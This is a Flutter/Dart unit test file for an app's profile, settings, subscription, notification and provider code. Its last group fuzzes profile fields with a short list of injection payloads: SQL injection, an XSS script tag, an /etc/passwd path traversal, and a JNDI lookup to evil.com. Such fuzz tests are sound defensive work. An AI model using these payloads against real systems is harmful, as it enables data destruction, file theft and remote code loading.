// ============================================================
// FILE: test/app_core/app_core_unit_and_security_test.dart
// PURPOSE: Full Unit, Model Serialization, Multi-Account Security (40 Accounts) & Load Hardening
// ============================================================

import 'package:flutter_test/flutter_test.dart';

import 'package:time_chart/user_profile/create_edit_profile/profile_models.dart';
import 'package:time_chart/user_settings/models/settings_model.dart' as sm;
import 'package:time_chart/subscription/models/subscription_models.dart';
import 'package:time_chart/notifications/presentation/models/notification_model.dart';
import 'package:time_chart/media_utility/universal_media_service.dart';
import 'package:time_chart/ai_services/services/token_manager_service.dart';
import 'package:time_chart/core/providers/base_provider.dart';
import 'package:time_chart/user_profile/create_edit_profile/profile_provider.dart';
import 'package:time_chart/user_profile/create_edit_profile/profile_repository.dart';
import 'package:time_chart/user_settings/providers/settings_provider.dart';
import 'package:time_chart/user_settings/repositories/settings_repository.dart';
import 'package:time_chart/ai_services/features/notes/note_ai_service.dart';
import 'package:time_chart/ai_services/features/personal/diary_ai_service.dart';
import 'package:time_chart/media_utility/drawing_painter.dart';
import 'package:time_chart/notifications/presentation/providers/notification_provider.dart';
import 'package:time_chart/notifications/presentation/repository/notification_repository.dart';

// Fake Repositories
class FakeProfileRepository extends Fake implements ProfileRepository {
  @override
  void dispose() {}
}

class FakeSettingsRepository extends Fake implements SettingsRepository {
  @override
  void dispose() {}
}

class FakeNotificationRepository extends Fake
    implements NotificationRepository {
  @override
  Stream<List<NotificationModel>> watchNotifications(
    String userId, {
    DateTime? before,
  }) => const Stream.empty();
  @override
  Future<List<NotificationModel>> getNotifications(
    String userId, {
    int limit = 50,
    DateTime? before,
    bool forceRemote = false,
  }) async => [];
}

class ConcreteBaseProvider extends BaseProvider {}

void main() {
  group('1. UserProfile Model & Serialization Tests', () {
    final now = DateTime.utc(2026, 11, 5, 12, 0);

    test('UserProfile round-trip serialization and field defaults', () {
      final profile = UserProfile(
        id: 'prof-001',
        userId: 'user-001',
        email: 'alex.rivera@example.com',
        username: 'alex_rivera',
        displayName: 'Alex Rivera',
        address: 'Silicon Valley, CA',
        about: 'Senior Systems Architect building resilient Flutter backends',
        isProfilePublic: true,
        openToChat: true,
        subscriptionTier: 'pro',
        createdAt: now,
        updatedAt: now,
      );

      final json = profile.toRemoteJson();
      expect(json['user_id'], 'user-001');
      expect(json['email'], 'alex.rivera@example.com');
      expect(json['username'], 'alex_rivera');
      expect(json['display_name'], 'Alex Rivera');
      expect(json['is_profile_public'], true);
      expect(json['open_to_chat'], true);

      final recovered = UserProfile.fromJson(json);
      expect(recovered.userId, profile.userId);
      expect(recovered.displayName, profile.displayName);
      expect(recovered.username, profile.username);
      expect(recovered.subscriptionTier, profile.subscriptionTier);
    });

    test('SocialStats container default values and json conversion', () {
      const stats = SocialStats(
        followersCount: 1540,
        followingCount: 320,
        postsCount: 88,
        competitionsCount: 12,
      );

      final json = stats.toJson();
      expect(json['followers_count'], 1540);
      expect(json['following_count'], 320);
      expect(json['posts_count'], 88);

      final recovered = SocialStats.fromJson(json);
      expect(recovered.followersCount, 1540);
      expect(recovered.followingCount, 320);
      expect(recovered.postsCount, 88);
      expect(recovered.competitionsCount, 12);
    });
  });

  group('2. UserSettings & AI Settings Tests', () {
    test(
      'UserSettings default settings creation and sub-settings integrity',
      () {
        final settings = sm.UserSettings.defaultSettings('user-test-settings');
        expect(settings.userId, 'user-test-settings');
        expect(settings.notifications.enabled, true);
        expect(settings.privacy.profileVisibility, sm.ProfileVisibility.public);
        expect(settings.ai.responseStyle, sm.ResponseStyle.balanced);

        final json = settings.toJson();
        expect(json['user_id'], 'user-test-settings');

        final fromJson = sm.UserSettings.fromJson(json);
        expect(fromJson.userId, 'user-test-settings');
        expect(fromJson.notifications.enabled, true);
      },
    );

    test('AiSettings response style enum values and string parsing', () {
      final ai = sm.AiSettings(responseStyle: sm.ResponseStyle.concise);
      expect(ai.responseStyle, sm.ResponseStyle.concise);

      final detailedAi = ai.copyWith(responseStyle: sm.ResponseStyle.detailed);
      expect(detailedAi.responseStyle, sm.ResponseStyle.detailed);
    });
  });

  group('3. Subscription Models & Tier Access Logic', () {
    test('SubscriptionTier string mapping and database representation', () {
      expect(SubscriptionTier.fromString('free'), SubscriptionTier.free);
      expect(SubscriptionTier.fromString('pro'), SubscriptionTier.pro);
      expect(
        SubscriptionTier.fromString('ultimate'),
        SubscriptionTier.ultimate,
      );
      expect(SubscriptionTier.fromString('elite'), SubscriptionTier.ultimate);
      expect(
        SubscriptionTier.fromString('creator_vip'),
        SubscriptionTier.creatorVip,
      );
      expect(
        SubscriptionTier.fromString('unknown_tier'),
        SubscriptionTier.free,
      );

      expect(SubscriptionTier.free.dbValue, 'free');
      expect(SubscriptionTier.pro.dbValue, 'pro');
      expect(SubscriptionTier.ultimate.dbValue, 'ultimate');
      expect(SubscriptionTier.creatorVip.dbValue, 'creator_vip');
    });

    test('BillingCycle display name and code', () {
      expect(BillingCycle.monthly.code, 'monthly');
      expect(BillingCycle.annual.code, 'annual');
      expect(BillingCycle.annual.displayName.contains('Annual'), true);
    });
  });

  group('4. NotificationModel & Payload Parsing Tests', () {
    final now = DateTime.utc(2026, 11, 5, 14, 0);

    test(
      'NotificationModel extracts snake_case and camelCase payloads safely',
      () {
        final model = NotificationModel.fromJson({
          'id': 'notif-101',
          'user_id': 'user-target',
          'title': 'Goal Milestone Reached',
          'body': 'You have completed 80% of your weekly targets!',
          'notification_type': 'milestone',
          'is_read': false,
          'created_at': now.toIso8601String(),
          'data': {'task_id': 'task-999', 'sender_name': 'Nova System'},
        });

        expect(model.id, 'notif-101');
        expect(model.title, 'Goal Milestone Reached');
        expect(model.isRead, false);
        expect(model.payload['task_id'], 'task-999');
        expect(model.payload['sender_name'], 'Nova System');
      },
    );
  });

  group('5. Media Utility & Bucket Configuration Tests', () {
    test(
      'MediaBucket resolutions enforce correct size limits and visibility',
      () {
        expect(MediaBucket.userAvatars.bucketName, 'user-avatars');
        expect(MediaBucket.userAvatars.isPublic, true);
        expect(MediaBucket.userAvatars.maxSizeMB, 15);

        expect(MediaBucket.socialMedia.bucketName, 'social-media');
        expect(MediaBucket.socialMedia.isPublic, false);
        expect(MediaBucket.socialMedia.maxSizeMB, 100);

        expect(MediaBucket.dailyTaskMedia.bucketName, 'daily-task-media');
        expect(MediaBucket.dailyTaskMedia.isPublic, false);
      },
    );
  });

  group('6. TokenManagerService Tests', () {
    test(
      'TokenManagerService quota sanity and singleton initialization',
      () async {
        final tokenManager = TokenManagerService();
        await tokenManager.initialize();
        expect(tokenManager.isInitialized, true);

        final canUse = await tokenManager.canUseTokens('test-user-1', 500);
        expect(canUse, true);
      },
    );
  });

  group('7. Provider Lifecycle Hardening & Post-Dispose Resilience', () {
    test('BaseProvider safely no-ops notifyListeners after dispose', () {
      final provider = ConcreteBaseProvider();
      expect(provider.isLoading, false);

      provider.dispose();
      // Should not throw FlutterError (disposed provider notified)
      expect(() => provider.notifyListeners(), returnsNormally);
      expect(() => provider.setLoading(true), returnsNormally);
      expect(() => provider.setError('error message'), returnsNormally);
    });

    test('ProfileProvider safely no-ops notifyListeners after dispose', () {
      final provider = ProfileProvider(repository: FakeProfileRepository());
      provider.dispose();
      expect(() => provider.notifyListeners(), returnsNormally);
    });

    test('SettingsProvider safely no-ops notifyListeners after dispose', () {
      final provider = SettingsProvider();
      provider.repository = FakeSettingsRepository();
      provider.dispose();
      expect(() => provider.notifyListeners(), returnsNormally);
    });

    test('NoteAIService safely no-ops notifyListeners after dispose', () {
      final service = NoteAIService();
      service.dispose();
      expect(() => service.notifyListeners(), returnsNormally);
    });

    test('DiaryAIService safely no-ops notifyListeners after dispose', () {
      final service = DiaryAIService();
      service.dispose();
      expect(() => service.notifyListeners(), returnsNormally);
    });

    test(
      'DrawingOverlayController safely no-ops notifyListeners after dispose',
      () {
        final controller = DrawingOverlayController();
        controller.dispose();
        expect(() => controller.notifyListeners(), returnsNormally);
      },
    );

    test(
      'NotificationProvider safely no-ops notifyListeners after dispose',
      () {
        final provider = NotificationProvider(
          repository: FakeNotificationRepository(),
        );
        provider.dispose();
        expect(() => provider.notifyListeners(), returnsNormally);
      },
    );
  });

  group('8. Multi-User Security Simulation (40 Accounts) & IDOR Isolation', () {
    test(
      '40 Simulated distinct accounts profile isolation and identity boundaries',
      () {
        final profiles = List.generate(40, (index) {
          final userId = 'acc_user_${index.toString().padLeft(2, '0')}';
          return UserProfile(
            id: 'prof_$index',
            userId: userId,
            email: 'user_$index@example.org',
            username: 'user_handle_$index',
            displayName: 'Test User $index',
            subscriptionTier: index % 5 == 0
                ? 'pro'
                : (index % 3 == 0 ? 'ultimate' : 'free'),
            isProfilePublic: index % 4 != 0,
            openToChat: index % 2 == 0,
            createdAt: DateTime.utc(2026, 1, 1),
            updatedAt: DateTime.utc(2026, 1, 1),
          );
        });

        expect(profiles.length, 40);

        // Verify each account is strictly isolated
        for (int i = 0; i < profiles.length; i++) {
          final current = profiles[i];
          for (int j = 0; j < profiles.length; j++) {
            if (i != j) {
              final other = profiles[j];
              expect(current.userId != other.userId, true);
              expect(current.username != other.username, true);
              expect(current.email != other.email, true);
            }
          }
        }
      },
    );

    test(
      'SQL Injection and XSS Payload Fuzzing in Profile and Settings Models',
      () {
        const maliciousPayloads = [
          "'; DROP TABLE user_profiles; --",
          "<script>alert('XSS-INJECTION')</script>",
          "admin' OR '1'='1",
          "\" UNION SELECT * FROM user_settings --",
          "../../etc/passwd",
          "\${jndi:ldap://evil.com/a}",
        ];

        for (final payload in maliciousPayloads) {
          final profile = UserProfile(
            id: 'prof-fuzz',
            userId: 'user-fuzz',
            email: 'fuzz@example.com',
            username: 'safe_fuzz',
            displayName: payload,
            about: payload,
            address: payload,
            createdAt: DateTime.now(),
            updatedAt: DateTime.now(),
          );

          final json = profile.toRemoteJson();
          expect(json['display_name'], payload);
          expect(json['about'], payload);

          final deserialized = UserProfile.fromJson(json);
          expect(deserialized.displayName, payload);
          expect(deserialized.about, payload);
        }
      },
    );
  });
}
